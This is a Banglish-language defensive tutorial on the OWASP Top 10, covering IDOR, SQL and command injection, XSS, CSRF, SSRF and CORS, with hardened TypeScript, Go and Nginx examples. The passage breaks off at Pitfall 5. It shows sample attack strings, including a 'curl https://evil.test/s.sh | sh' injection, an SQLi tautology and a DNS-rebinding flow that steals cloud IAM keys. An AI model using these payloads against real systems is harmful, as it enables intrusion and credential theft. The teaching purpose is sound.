---
title: "Web Application Security (OWASP Top 10)"
description: "Defend web apps against OWASP Top 10 threats: SQL/command injection, XSS, CSP, CSRF, SSRF, IDOR, CORS, security headers, and input/output handling."
---

# Web Application Security (OWASP Top 10)

> Fast ar scalable backend banano jothesto na — ekta chhoto SQL injection, IDOR, ba SSRF flaw puro database leak ba cloud account takeover ghotate pare. Ei module-e OWASP Top 10 er core attack vectors ar tader production defense-in-depth architecture shikhbo.

**Prerequisites:** [Security Fundamentals & Threat Modeling](/track-12-security/01-security-fundamentals-threat-modeling) · [HTTP Evolution](/track-02-networking/04-http-evolution) · [JWTs & Session Management](/track-12-security/04-jwt-and-session-management) · [Authorization Models](/track-12-security/05-authorization-models)

## 1. Core Intuition & Problem Statement

Dhorun apnar fintech backend sub-50ms p99 latency dey ar 99.99% available. Launch er 72 hours por alert ashlo: ekjon attacker `/api/v1/invoices/10482` er jaygay `10483`, `10484` iterate kore 50,000 customer er invoice PDF scrape koreche (IDOR), ar webhook URL validator bypass kore AWS metadata IP `169.254.169.254` theke production IAM keys churi koreche (SSRF). Infrastructure rock-solid chilo, kintu application-layer security bugs puro system compromise kore dilo.

Ekta simple analogy bhabun: **ekta high-security office building**. Gate-e strong TLS lock ache ar reception-e ID card verify (authentication) hoy. Kintu keu jodi visitor form-e lekhe `Rahim; open vault 3` ar guard shetake instruction bhebe execute kore (**Injection**), ba employee onno team er unlocked cabinet theke file niye jay (**Broken Access Control / IDOR**), ba reception phone diye internal server room-e call kore secrets ber kore (**SSRF**) — tahole gate er lock kono kaj-e ashbe na.

**OWASP Top 10** holo real-world breach data theke compile kora web application er shobcheye critical vulnerabilities er standard taxonomy. Defense chara je failure modes ghote:

- **Broken Access Control (A01) & IDOR:** Authenticated user onno user ba tenant er data read, update, ba delete kore.
- **Injection (A03 — SQL & Command):** Untrusted input database query ba OS shell command-e code hishebe run hoye full DB dump ba Remote Code Execution (RCE) ghotay.
- **Browser-Side Attacks (XSS, CSRF, CORS misconfiguration):** Attacker victim er browser ke weaponize kore session hijack ba unauthorized API calls chalay.
- **SSRF (A10):** App server ke internal VPC proxy baniye cloud metadata, Redis, ba internal admin APIs access kora hoy.

SaaS apps, payment APIs, webhook engines, ar SPAs shob jaygay ei threats thake. Ekta WAF boshano jothesto na — defense protita architectural boundary te enforce korte hoy.

## 2. Architecture & Visual Diagram

Web application security ekta **defense-in-depth pipeline**: incoming request ar outgoing response multiple independent security gates cross kore, jate ekta layer fail korleo porer layer blast radius limit kore.

```mermaid
flowchart LR
    Client["Browser / API Client"]
    Edge["Edge / Reverse Proxy (TLS + WAF + Size Cap)"]
    Headers["Security Headers & Strict CORS"]
    AuthN["AuthN + CSRF / Fetch-Metadata"]
    Validator["Strict Input Validator (Allowlist Schema)"]
    AuthZ["Server-Side AuthZ (Tenant + Owner Scope)"]
    App["App Service Logic"]
    DB["PostgreSQL (Parameterized Queries)"]
    Egress["SSRF-Safe Dialer / Egress Proxy"]
    Resp["Context-Aware Encoder + Nonce CSP"]

    Client -->|"HTTPS Request"| Edge
    Edge -->|"Filtered Traffic"| Headers
    Headers -->|"Origin Verified"| AuthN
    AuthN -->|"Session + CSRF OK"| Validator
    Validator -->|"Typed Input"| AuthZ
    AuthZ -->|"Scoped Access"| App
    App -->|"Prepared Statement"| DB
    App -->|"Pinned Public IP"| Egress
    App --> Resp
    Resp -->|"Hardened Response"| Client
```

**Pipeline walkthrough:**
1. **Edge & Reverse Proxy:** TLS termination, rate limiting, request payload cap (e.g., 1 MB JSON limit), ar baseline WAF rules apply kore ([Network Security & DDoS Protection](/track-12-security/08-network-security-ddos)).
2. **Headers & CORS Gate:** Incoming `Origin` exact allowlist er shathe verify kore ar outgoing response-e HSTS, CSP, `X-Content-Type-Options`, ar `Referrer-Policy` inject kore.
3. **AuthN + CSRF Layer:** Session verify kore ([JWTs & Session Management](/track-12-security/04-jwt-and-session-management)) ar state-changing browser calls-e `SameSite`, `Sec-Fetch-Site`, ar CSRF token check kore.
4. **Input Validation & AuthZ:** Schema allowlist diye input validate kore, tarpor database query tei tenant ar object ownership (IDOR prevention) enforce kore.
5. **Sink Protection:** DB te parameterized query, outbound HTTP te SSRF-safe dialer/egress proxy, ar browser response-e context-aware output encoding + strict CSP enforce kore.

## 3. Deep Dive & Working Mechanism

### 3.1 Broken Access Control & IDOR (OWASP A01)

**Broken Access Control** OWASP Top 10 er #1 risk. Etar common form holo **IDOR (Insecure Direct Object Reference)**, API security te jake **BOLA (Broken Object Level Authorization)** bole.

**Attack mechanism:** User A (`tenant_id = org_10`, `user_id = usr_42`) `GET /api/v1/orders/5001` call kore. Backend shudhu valid session check kore `SELECT * FROM orders WHERE id = $1` chalay. User A ID change kore `5002` pathale onno tenant (`org_99`) er order leak hoy. Related variants: **BFLA (Broken Function Level Authorization)** jekhane normal user `/api/admin/export` call kore missing role check er karone, ar **Mass Assignment** jekhane request JSON direct ORM model-e bind hoye `"role": "admin"` inject kore.

**Defense:**
- **Scope every query by principal:** Ownership predicate directly SQL-e rakhun (`WHERE id = $1 AND tenant_id = $2 AND owner_id = $3`). Multi-tenant SaaS-e PostgreSQL Row-Level Security (RLS) second guard hishebe enable korun ([Multi-Tenancy & SaaS](/track-10-architecture-patterns/08-multi-tenancy-saas), [Authorization Models](/track-12-security/05-authorization-models)).
- **UUIDv4 is friction, not AuthZ:** Sequential IDs (`5001`) er jaygay UUIDv4 enumeration stop kore, kintu leaked log/URL theke UUID pawa gele server-side ownership check chara IDOR still exploitable.
- **Return `404` on cross-tenant access:** `403` dile attacker jane object exist kore (existence oracle); `404 Not Found` sheta hide kore.
- **Explicit DTO allowlists:** Request body theke shudhu allowed mutable fields pick korun.

### 3.2 Injection: SQL Injection & OS Command Injection (OWASP A03)

Shob injection er root cause ektai: **untrusted data ar executable code ek-i interpreter channel-e mix kora**.

#### SQL Injection (SQLi)

String concatenation (`"SELECT * FROM users WHERE email = '" + email + "'"`) e attacker `' OR '1'='1' --` pathale SQL parser notun Abstract Syntax Tree (AST) build kore. Union-based SQLi full tables dump kore, ar time-based blind SQLi (`pg_sleep(5)`) bit-by-bit data extract kore.

**How Parameterized Queries stop SQLi:** PostgreSQL Extended Query Protocol dui step-e kaj kore:
1. **Parse:** Client query template pathay (`WHERE email = $1`). Database fixed AST compile kore jekhane `$1` ekta literal value slot, SQL grammar node na.
2. **Bind & Execute:** User input raw parameter hishebe bind hoy; SQL parser ar invoke hoy na, tai syntax breakout mathematically impossible.

**Dynamic identifiers edge case:** Table names, column names, ar `ORDER BY` direction parameterize kora jay na. User-controlled sort keys shobshomoy hardcoded static allowlist map (`created_at`, `total_cents`) diye resolve korun; mismatch hole `400 Bad Request` return korun.

#### OS Command Injection

Backend jokhon `ImageMagick`, `pdfinfo`, ba `ffmpeg` invoke kore shell diye (`child_process.exec("convert " + file)` ba `sh -c`), attacker `; curl https://evil.test/s.sh | sh` diye RCE pay.

**Defense:**
1. Prefer native in-process libraries over spawning subprocesses.
2. **Zero shell execution:** Direct `execve` APIs use korun — Node.js-e `execFile("pdfinfo", ["--", filePath])` (`shell: false`) ar Go-te `exec.Command("pdfinfo", "--", filePath)`. Shell metacharacters (`;`, `|`, `$()`) literal `argv` string hoye jay.
3. **Stop Argument Injection:** End-of-options delimiter `--` pass korun jate `-rf` ba `--checkpoint-action` filename flag hishebe parse na hoy, ar filenames regex allowlist (`^[a-zA-Z0-9_-]+\.pdf$`) + canonical `path.resolve` root check diye guard korun.

### 3.3 Cross-Site Scripting (XSS) & Content Security Policy (CSP)

XSS victim er browser-e app er origin (`https://app.example.com`) context-e attacker JS execute kore — DOM, `localStorage`, CSRF tokens, ar authenticated API calls shob compromise hoy.

- **Stored XSS:** Malicious payload DB-te save hoy (bio, comment) ar shob viewer er browser-e run hoy.
- **Reflected XSS:** URL query param encoding chara HTML response-e echo hoy.
- **DOM-Based XSS:** Client JS untrusted data (`location.hash`, query params) dangerous sinks-e (`innerHTML`, `document.write`, `eval`, ba `href = "javascript:..."`) write kore.

**Defense Layer 1 — Context-Aware Escaping & Sanitization:**
Auto-escaping engines (React JSX, Go `html/template`) text nodes protect kore, kintu `dangerouslySetInnerHTML`, `v-html`, ar dynamic `href`/`src` protect kore na. Dynamic URLs er jonno protocol allowlist (`https:`, `http:`, `mailto:`) enforce korun; rich HTML/Markdown **DOMPurify** strict allowlist diye sanitize korun.

**Defense Layer 2 — Nonce-Based Strict CSP (CSP Level 3):**
Host allowlists (`script-src 'self' https://cdn.jsdelivr.net`) JSONP ba third-party script gadgets diye bypass hoy. Modern defense holo per-request 128-bit random base64 nonce:

`Content-Security-Policy: default-src 'none'; script-src 'nonce-R4nd0m128B1t' 'strict-dynamic'; style-src 'self'; img-src 'self' https:; connect-src 'self'; base-uri 'none'; frame-ancestors 'none'; object-src 'none'; form-action 'self'`

Shudhu matching nonce thaka scripts-i browser run korbe; `'strict-dynamic'` legitimately loaded scripts theke dynamically create kora scripts-e trust propagate kore. Rollout er age 1–2 weeks `Content-Security-Policy-Report-Only` header diye violations monitor korun.

### 3.4 Cross-Site Request Forgery (CSRF)

CSRF browser er **ambient authority** exploit kore: victim `https://evil.test` visit korle ekta hidden `<form>` `https://bank.example.com/transfer`-e POST pathay, ar browser automatically `bank.example.com` er session cookies attach kore dey.

**Defense-in-Depth against CSRF:**
1. **`SameSite` Cookies:** Session cookie te `SameSite=Lax; Secure; HttpOnly` set korun (`SameSite=Strict` for admin/fintech). `Lax` cross-site POST/PUT/DELETE requests-e cookie block kore kintu top-level GET links working rakhe.
2. **Fetch Metadata (`Sec-Fetch-Site`):** Modern browsers non-spoofable `Sec-Fetch-Site` header pathay (`same-origin`, `same-site`, `cross-site`, `none`). State-changing middleware-e `Sec-Fetch-Site: cross-site` reject korle stateless CSRF barrier pawa jay.
3. **Synchronizer Anti-CSRF Token:** High-sensitivity actions-e server session-bound 256-bit random token generate kore; frontend custom header (`X-CSRF-Token`) ba form field-e pathay. Cross-site attacker SOP er karone token read korte pare na.
4. **No state mutations on `GET`:** `GET` endpoints `SameSite=Lax` ar `<img>` tags diye trigger hoy; shob mutation `POST`/`PUT`/`PATCH`/`DELETE`-e rakhun.

> Pure `Authorization: Bearer` APIs (zero cookie auth) naturally CSRF-immune, tobe `localStorage` tokens XSS-e exposed hoy — trade-off details in [JWTs & Session Management](/track-12-security/04-jwt-and-session-management).

### 3.5 Server-Side Request Forgery (SSRF — OWASP A10)

User-supplied URLs fetch kora features — webhook delivery ([Webhooks](/track-03-api-design/08-webhooks)), link previews, avatar imports, headless Chrome PDF rendering — attacker ke server er VPC identity use kore internal targets hit korte dey: AWS IMDSv1 (`169.254.169.254`), localhost Redis (`127.0.0.1:6379`), ba Kubernetes APIs.

```mermaid
sequenceDiagram
    participant Attacker
    participant AppServer as "App Server (Inside VPC)"
    participant DNS as "Attacker DNS Server"
    participant IMDS as "Cloud Metadata (169.254.169.254)"

    Attacker->>AppServer: POST /preview url=http://rebind.evil.test
    AppServer->>DNS: Lookup rebind.evil.test (Validation)
    DNS-->>AppServer: 93.184.216.34 (Public IP, TTL=0s)
    Note over AppServer: Naive check passes public IP
    AppServer->>DNS: Lookup rebind.evil.test (HTTP Connect)
    DNS-->>AppServer: 169.254.169.254 (Metadata IP)
    AppServer->>IMDS: GET /latest/meta-data/iam/security-credentials/
    IMDS-->>AppServer: Temporary IAM Credentials
    AppServer-->>Attacker: Preview leaks IAM keys
```

Naive `dns.lookup()` check **DNS Rebinding (TOCTOU)** diye bypass hoy (prothom lookup public IP, 0s TTL er por second lookup `169.254.169.254`), ar **HTTP 302 Redirect** diye public URL theke internal IP-te jump kora jay.

**Complete SSRF Defense:**
1. **Infrastructure Layer:** Cloud-e **IMDSv2** enforce korun (PUT session token header mandatory). Outbound user fetches dedicated egress proxy (Envoy/Squid) ba isolated VPC subnet diye route korun jekhane RFC 1918 / link-local routing blocked.
2. **Dial-Time IP Pinning:** Custom `DialContext` (Go) ba custom agent (Node.js) diye DNS resolve kore protita IP validate korun ar **shei exact pinned IP tei TCP socket dial korun** (no second lookup).
3. **Complete Non-Public Blocklist:** Block `0.0.0.0/8`, `10.0.0.0/8`, `100.64.0.0/10` (CGNAT), `127.0.0.0/8`, `169.254.0.0/16` (link-local/IMDS), `172.16.0.0/12`, `192.168.0.0/16`, IPv6 `::1/128`, `fc00::/7`, `fe80::/10`, ar IPv4-mapped IPv6 (`::ffff:169.254.169.254` unmap kore check korun).
4. **Scheme & Redirects:** Shudhu `http`/`https` allow korun (block `file://`, `gopher://`, `dict://`); redirects disable korun ba protita hop (max 3) re-validate korun.

### 3.6 CORS Done Right

Same-Origin Policy (SOP) origin define kore `scheme + host + port` diye. **CORS** browser ke explicitly bole kon external origin API response read korte parbe. Critical rule: **CORS is NOT server-side authentication** — `curl` ar backend scripts CORS ignore kore.

- **Preflight (`OPTIONS`):** `application/json`, `PUT`/`DELETE`, ba custom headers (`Authorization`, `X-CSRF-Token`) browser preflight trigger kore, ja protita call-e 1 extra RTT (30–150ms) add kore. `Access-Control-Max-Age: 7200` set kore preflight cache korun (Chromium caps at 7200s, Firefox 86400s).
- **Exact-match allowlist:** Incoming `Origin` static set er shathe exact equality check korun — substring (`includes("example.com")`) ba unanchored regex (`example.com.evil.test`) bypass hoy.
- **Never reflect arbitrary `Origin` or `null`:** `*` + `Access-Control-Allow-Credentials: true` browser reject kore; tai blind `Origin` reflection korle je kono site credentialed user data read korte pare. Sandboxed `<iframe>` theke `Origin: null` ashe — kokhono `null` allow korben na.
- **Always send `Vary: Origin`:** Dynamic CORS headers thakle `Vary: Origin` chara CDNs ek origin er CORS response onno origin ke serve kore (cache poisoning).

### 3.7 Security Headers

HTTP response headers ~300–500 bytes overhead-e browser security engines activate kore:

| Header | Production Value | Threat Mitigated |
|---|---|---|
| `Strict-Transport-Security` | `max-age=63072000; includeSubDomains; preload` | SSL stripping & HTTP downgrade ([TLS & HTTPS](/track-02-networking/05-tls-and-https)) |
| `Content-Security-Policy` | `default-src 'none'; script-src 'nonce-...' 'strict-dynamic'; frame-ancestors 'none'` | XSS execution & clickjacking |
| `X-Content-Type-Options` | `nosniff` | MIME-sniffing uploaded text/images as JS |
| `Referrer-Policy` | `strict-origin-when-cross-origin` | Leaking sensitive URL paths/tokens cross-origin |
| `Permissions-Policy` | `camera=(), microphone=(), geolocation=()` | Abusing browser hardware APIs via 3rd-party scripts |
| `Cross-Origin-Opener-Policy` | `same-origin` | Cross-origin window leaks & Spectre process isolation |
| `Cross-Origin-Resource-Policy` | `same-origin` | Unauthorized cross-origin asset/API embedding |

> Legacy `X-XSS-Protection` deprecated (XS-Leak risk) — omit it or set `0`, ar clickjacking er jonno CSP `frame-ancestors 'none'` use korun.

### 3.8 Input Validation & Output Encoding

Golden rule: **Validate strictly on input (allowlist), encode/parameterize strictly at output (context-specific).**

- **Input validation:** Blocklists (`<script>`, `DROP TABLE`) easily bypassed hoy (`<svg/onload=...>`, `DR/**/OP`). Strict allowlist schema use korun: exact type, length limits (`username` 3–32 chars matching `^[a-zA-Z0-9_]+$`), numeric ranges, ar enum values. Unicode normalize (NFC) ar URL decode ekbar kore validate korun, invalid input silently mutate na kore `400 Bad Request` reject korun, ar edge-e body size cap (1 MB JSON) boshan.
- **Output encoding:** Raw validated data DB-te store korun (DB-te HTML-encode korben na, karon same string pore JSON, CSV, ba mobile push-e jete pare). Final sink-e context-specific encoding apply korun: HTML entities for HTML body, `$1` parameter binding for SQL, `JSON.stringify` + `application/json` + `nosniff` for JSON, `encodeURIComponent` + scheme allowlist for URLs.

## 4. Practical Examples (Code / SQL / Config)

### Example 1: SQLi-Safe, IDOR-Safe, Command-Safe Service (TypeScript / Node.js 20+)

Ek-i service-e static `ORDER BY` allowlist, parameterized PostgreSQL query with tenant/owner scoping, canonical path traversal check, ar shell-free `execFile` with `--` delimiter:

```ts
import { execFile } from "node:child_process";
import { promisify } from "node:util";
import path from "node:path";
import type { Pool } from "pg";

const execFileAsync = promisify(execFile);

// Dynamic SQL identifiers cannot be parameterized; map strictly via static allowlists
const SORT_COLS: Readonly<Record<string, string>> = Object.freeze({
  created_at: "created_at",
  total_cents: "total_cents",
});
const SORT_DIRS: Readonly<Record<string, "ASC" | "DESC">> = Object.freeze({ asc: "ASC", desc: "DESC" });
const UUID_V4 = /^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/i;
const SAFE_PDF = /^[a-zA-Z0-9_-]{1,64}\.pdf$/;
const STORAGE_ROOT = path.resolve("/var/app/invoices");
const CMD_TIMEOUT_MS = 5_000;

interface AuthContext {
  readonly userId: string;
  readonly tenantId: string;
}

export async function listInvoices(
  db: Pool,
  auth: AuthContext,
  query: { sortBy?: unknown; dir?: unknown; limit?: unknown }
) {
  const col = SORT_COLS[typeof query.sortBy === "string" ? query.sortBy : "created_at"];
  const dir = SORT_DIRS[typeof query.dir === "string" ? query.dir.toLowerCase() : "desc"];
  const limit = Number(query.limit ?? 20);
  if (!col || !dir || !Number.isInteger(limit) || limit < 1 || limit > 100) {
    throw new Error("VALIDATION_ERROR: Invalid sort or pagination");
  }

  // Only allowlisted static tokens enter SQL syntax; all user values are bound via $1..$3
  const sql = `
    SELECT id, invoice_number, total_cents, created_at
    FROM invoices
    WHERE tenant_id = $1 AND owner_id = $2
    ORDER BY ${col} ${dir}
    LIMIT $3
  `;
  const { rows } = await db.query(sql, [auth.tenantId, auth.userId, limit]);
  return rows;
}

export async function getInvoicePageCount(db: Pool, auth: AuthContext, invoiceId: string): Promise<number> {
  if (!UUID_V4.test(invoiceId)) throw new Error("VALIDATION_ERROR: Invalid invoice ID");

  // Scope directly by tenant_id + owner_id to prevent cross-tenant IDOR (return 404 semantics)
  const { rows } = await db.query<{ storage_filename: string }>(
    `SELECT storage_filename FROM invoices WHERE id = $1 AND tenant_id = $2 AND owner_id = $3`,
    [invoiceId, auth.tenantId, auth.userId]
  );
  if (rows.length === 0) throw new Error("NOT_FOUND: Invoice not found");

  const filename = rows[0].storage_filename;
  if (!SAFE_PDF.test(filename)) throw new Error("INTEGRITY_ERROR: Unsafe filename");

  // Canonicalize and confirm path stays inside STORAGE_ROOT (blocks ../ traversal)
  const targetPath = path.resolve(STORAGE_ROOT, filename);
  if (!targetPath.startsWith(`${STORAGE_ROOT}${path.sep}`)) {
    throw new Error("SECURITY_ERROR: Path traversal blocked");
  }

  // shell: false + "--" delimiter blocks both OS command injection and flag injection
  const { stdout } = await execFileAsync("pdfinfo", ["--", targetPath], {
    shell: false,
    timeout: CMD_TIMEOUT_MS,
    maxBuffer: 64 * 1024,
  });
  const match = /^Pages:\s+(\d+)$/m.exec(stdout);
  if (!match) throw new Error("PARSE_ERROR: Page count unavailable");
  return Number.parseInt(match[1], 10);
}
```

**Keno eta solid:** `SORT_COLS` dynamic `ORDER BY` SQLi atkay, `WHERE id = $1 AND tenant_id = $2 AND owner_id = $3` ekshathe SQLi ar IDOR solve kore, `path.resolve` root prefix check path traversal block kore, ar `execFileAsync` (`shell: false`, `"--"`) OS command/argument injection bondho kore.

### Example 2: SSRF-Safe HTTP Client with Dial-Time IP Pinning (Go 1.22+)

Webhook delivery ba URL fetcher er jonno hardened Go `http.Client`, ja DNS rebinding, IPv4-mapped IPv6 bypass, non-public CIDRs, ar unsafe redirects block kore:

```go
package ssrfguard

import (
	"context"
	"errors"
	"fmt"
	"net"
	"net/http"
	"net/netip"
	"net/url"
	"time"
)

const (
	dialTimeout    = 3 * time.Second
	requestTimeout = 8 * time.Second
	maxRedirects   = 3
)

var (
	errBlockedIP     = errors.New("ssrf: non-public target IP blocked")
	errInvalidScheme = errors.New("ssrf: only http/https schemes allowed")
	blockedPrefixes  = []netip.Prefix{
		netip.MustParsePrefix("0.0.0.0/8"),
		netip.MustParsePrefix("10.0.0.0/8"),
		netip.MustParsePrefix("100.64.0.0/10"),   // CGNAT
		netip.MustParsePrefix("127.0.0.0/8"),     // Loopback
		netip.MustParsePrefix("169.254.0.0/16"),  // Link-local / Cloud IMDS
		netip.MustParsePrefix("172.16.0.0/12"),
		netip.MustParsePrefix("192.168.0.0/16"),
		netip.MustParsePrefix("::1/128"),
		netip.MustParsePrefix("fc00::/7"),
		netip.MustParsePrefix("fe80::/10"),
	}
)

func isPublicIP(ip net.IP) bool {
	addr, ok := netip.AddrFromSlice(ip)
	if !ok {
		return false
	}
	// Unmap ::ffff:169.254.169.254 so IPv4-mapped IPv6 bypasses fail closed
	addr = addr.Unmap()
	if !addr.IsGlobalUnicast() || addr.IsPrivate() || addr.IsLoopback() || addr.IsLinkLocalUnicast() {
		return false
	}
	for _, p := range blockedPrefixes {
		if p.Contains(addr) {
			return false
		}
	}
	return true
}

// NewSafeHTTPClient validates resolved IPs inside DialContext and dials the pinned IP directly
func NewSafeHTTPClient() *http.Client {
	resolver := &net.Resolver{}
	dialer := &net.Dialer{Timeout: dialTimeout, KeepAlive: 30 * time.Second}

	transport := &http.Transport{
		DialContext: func(ctx context.Context, network, addr string) (net.Conn, error) {
			host, port, err := net.SplitHostPort(addr)
			if err != nil {
				return nil, err
			}
			ips, err := resolver.LookupIP(ctx, "ip", host)
			if err != nil || len(ips) == 0 {
				return nil, fmt.Errorf("ssrf: dns lookup failed: %w", err)
			}
			for _, ip := range ips {
				if !isPublicIP(ip) {
					return nil, fmt.Errorf("%w: %s", errBlockedIP, ip)
				}
			}
			// Pin TCP connection to the already-validated IP (prevents DNS rebinding)
			return dialer.DialContext(ctx, network, net.JoinHostPort(ips[0].String(), port))
		},
		TLSHandshakeTimeout:   3 * time.Second,
		ResponseHeaderTimeout: 5 * time.Second,
	}

	return &http.Client{
		Transport: transport,
		Timeout:   requestTimeout,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			if len(via) >= maxRedirects {
				return errors.New("ssrf: redirect limit exceeded")
			}
			if req.URL.Scheme != "http" && req.URL.Scheme != "https" {
				return errInvalidScheme
			}
			return nil
		},
	}
}

func SafeGet(ctx context.Context, client *http.Client, rawURL string) (*http.Response, error) {
	u, err := url.Parse(rawURL)
	if err != nil || (u.Scheme != "http" && u.Scheme != "https") {
		return nil, errInvalidScheme
	}
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, u.String(), nil)
	if err != nil {
		return nil, err
	}
	return client.Do(req)
}
```

**Keno eta critical:** `DialContext`-e DNS resolve kore `addr.Unmap()` chalay ar direct `ips[0]` te socket open kore — second DNS resolution na thakay DNS rebinding impossible, ar `CheckRedirect` protita redirect hop-e scheme verify kore (plus `DialContext` automatically re-runs on the redirect target).

### Example 3: Security Headers & Exact-Match CORS Allowlist (Nginx)

Production Nginx reverse proxy config jekhane exact-match CORS allowlist (`map`), `Vary: Origin`, preflight caching, ar security headers with `always` flag configured:

```nginx
# Exact-match CORS allowlist (never reflect arbitrary Origin or use unanchored regex)
map $http_origin $cors_origin {
    default "";
    "https://app.example.com"   "https://app.example.com";
    "https://admin.example.com" "https://admin.example.com";
}

server {
    listen 443 ssl http2;
    server_name api.example.com;

    client_max_body_size 1m;
    server_tokens off;

    location /api/ {
        # Preflight OPTIONS handled at edge; cached 2 hours (Chromium cap)
        if ($request_method = OPTIONS) {
            add_header Access-Control-Allow-Origin $cors_origin always;
            add_header Access-Control-Allow-Credentials "true" always;
            add_header Access-Control-Allow-Methods "GET, POST, PUT, PATCH, DELETE, OPTIONS" always;
            add_header Access-Control-Allow-Headers "Authorization, Content-Type, X-CSRF-Token" always;
            add_header Access-Control-Max-Age "7200" always;
            add_header Vary "Origin" always;
            add_header Content-Length 0;
            return 204;
        }

        # Declare security + CORS headers in the same location block (Nginx does not inherit parent add_header)
        add_header Strict-Transport-Security "max-age=63072000; includeSubDomains; preload" always;
        add_header Content-Security-Policy "default-src 'none'; frame-ancestors 'none'" always;
        add_header X-Content-Type-Options "nosniff" always;
        add_header Referrer-Policy "strict-origin-when-cross-origin" always;
        add_header Permissions-Policy "camera=(), microphone=(), geolocation=()" always;
        add_header Cross-Origin-Opener-Policy "same-origin" always;
        add_header Cross-Origin-Resource-Policy "same-origin" always;
        add_header Access-Control-Allow-Origin $cors_origin always;
        add_header Access-Control-Allow-Credentials "true" always;
        add_header Vary "Origin" always;

        proxy_pass http://app_backend;
        proxy_set_header Host $host;
        proxy_set_header X-Forwarded-Proto $scheme;
        proxy_read_timeout 15s;
    }
}
```

**Nginx note:** Child `location` block-e jekono `add_header` likhle Nginx parent `server` block er shob `add_header` drop kore dey; tai shob security headers ekshathe declare korun (ba reusable `include snippets/security-headers.conf;` use korun) ebong `always` flag din jate 4xx/5xx responses-eo headers thake.

## 5. System Designer's Trade-offs

| Defense Choice | Security Strength | Latency / Perf Cost | Operational Effort | Key Trade-off |
|---|---|---|---|---|
| **Nonce Strict CSP** vs Host Allowlist | Very High (blocks gadget bypasses) | ~0.1ms RNG per HTML; disables static HTML CDN caching | Medium (per-request nonce injection) | Best XSS shield; static sites-e CDN cache rakhte build-time SHA-256 hashes use korun |
| **`SameSite=Lax` + `Sec-Fetch-Site`** vs Synchronizer CSRF Token | High (modern browsers) vs Full (legacy too) | Zero DB state vs ~1–2ms session lookup | Low vs Medium | Stateless headers baseline er jonno ideal; fintech flows-e Synchronizer token add korun |
| **Isolated SSRF Egress Proxy** vs App `DialContext` | Very High (covers 3rd-party SDKs & Chrome PDF) | +1–3ms proxy hop | High (isolated VPC/proxy HA) | App dialer free & fast, kintu subprocess/3rd-party library bypass korte pare |
| **WAF** vs App-Layer Controls | Medium (bypassable via encoding) | +2–10ms edge inspection; false positives | Low–Medium | Virtual patching ar bot noise reduction-e useful, kokhono SQLi/AuthZ er replacement na |
| **PostgreSQL RLS** vs App `WHERE tenant_id` | Very High (DB enforces even on missed `WHERE`) | Minor planner cost (needs `(tenant_id, id)` index) | Medium (`SET LOCAL` + pool hygiene) | Cross-tenant IDOR stop kore; PgBouncer transaction pooling carefully configure lagbe |
| **Allowlist Schema Validation** vs Input Sanitization | High (fail-closed) | < 0.2ms | Low | Sanitization valid data corrupt kore (e.g., `O'Brien`) ar bypass-prone; allowlist predictable |

### When to use
- **Full Defense-in-Depth (Nonce CSP + CSRF Tokens + Egress Proxy + DB RLS):** Multi-tenant SaaS, fintech/payments, healthcare, ar high-compliance systems.
- **Stateless Baseline (`SameSite=Lax` + `Sec-Fetch-Site` + Parameterized SQL + Strict CORS + Security Headers):** Every production web app ar API from day one.

### When NOT to use
- **Do NOT use Nonce CSP on static edge-cached sites** jekhane dynamic HTML generation nei — SHA-256 script hashes use korun CDN cache hit rate dhore rakhte.
- **Do NOT add CSRF tokens to pure `Authorization: Bearer` APIs** je kokhono browser cookies accept kore na.
- **Do NOT treat a WAF as a substitute** for parameterized queries, output encoding, ba server-side AuthZ.

### Pros
- **Containment:** Ekta bug (missed escape ba missing `WHERE`) directly catastrophic breach-e convert hoy na.
- **Near-zero latency overhead:** Prepared statements query plan reuse improve kore, headers < 500 bytes, ar Fetch Metadata zero DB calls ney.
- **Compliance alignment:** SOC 2, ISO 27001, ar PCI-DSS audit baselines directly satisfy kore.

### Cons
- **Rollout friction:** Strict CSP legacy third-party scripts break korte pare; Report-Only monitoring phase lagbe.
- **Engineering discipline:** Custom dialers, DTO allowlists, ar RLS context require shared internal SDKs so teams do not bypass them.

### Alternatives
- **API Gateway Enforcement:** CORS, security headers, body limits, ar OpenAPI schema validation gateway layer-e centralize kora jay ([Proxies & API Gateways](/track-02-networking/07-proxies-and-api-gateways)).
- **Zero-Trust Access Proxy:** Admin dashboards public internet-e expose na kore Identity-Aware Proxy (Cloudflare Access / Tailscale) er pichone rakhle attack surface drastically kome.

## 6. Production Pitfalls & 1-Minute Cheat Sheet

### Pitfall 1: SQL Injection via Dynamic `ORDER BY` Despite Using an ORM
- **Symptom:** Prisma, GORM, ba TypeORM use korar poreo pentest-e SQL injection report ashche.
- **Root cause:** Developers assume ORM = 100% safe, kintu `queryRaw` ba `.Order(req.Sort)` e user input interpolate kore; parameter binding SQL identifiers protect kore na.
- **Fix:** Dynamic sort columns/directions static allowlist map diye resolve korun ar CI-te Semgrep/CodeQL rules enforce korun.

### Pitfall 2: SSRF Validator Bypassed via DNS Rebinding or HTTP 302 Redirect
- **Symptom:** URL validator `isPrivateIP(dns.lookup(host))` thakar poreo attacker AWS metadata ba internal Redis hit koreche.
- **Root cause:** Validation ar HTTP connect er majhe second DNS lookup 0s TTL attacker DNS theke `169.254.169.254` return kore, ba public URL `302 Found` diye internal IP-te redirect kore.
- **Fix:** Dial-time IP pinning (`DialContext`) + `netip.Addr.Unmap()` use korun, redirects disable/re-validate korun, ar cloud-e IMDSv2 + egress proxy enforce korun.

### Pitfall 3: CORS Credential Leak from Reflecting Arbitrary `Origin`
- **Symptom:** Authenticated API-te CORS error fix korar por je kono external site logged-in user er JSON data read korte parche.
- **Root cause:** Browser `*` + `Access-Control-Allow-Credentials: true` block kore bole developer blindly `req.headers.origin` echo koreche, ba weak regex (`/example\.com/`) use koreche ja `evil-example.com` match kore.
- **Fix:** Exact-match static allowlist (`Set` / Nginx `map`) use korun, `Origin: null` reject korun, ar `Vary: Origin` always pathan.

### Pitfall 4: IDOR on Export, Batch, or GraphQL Nested Endpoints
- **Symptom:** `GET /api/orders/:id` secure, kintu attacker `POST /api/orders/export-csv` ba presigned download route diye onno tenant er data niye geche.
- **Root cause:** Ownership checks shudhu primary CRUD controllers-e chilo; async export jobs ar nested resolvers-e `tenant_id` filter missed hoyeche.
- **Fix:** Authorization repository/data-access layer-e enforce korun (`TenantContext` mandatory), PostgreSQL RLS enable korun, ar CI-te cross-tenant IDOR integration tests (`404` assert) add korun.

### Pitfall 5: Stored XSS via `javascript:` URLs & Markdown Renderers
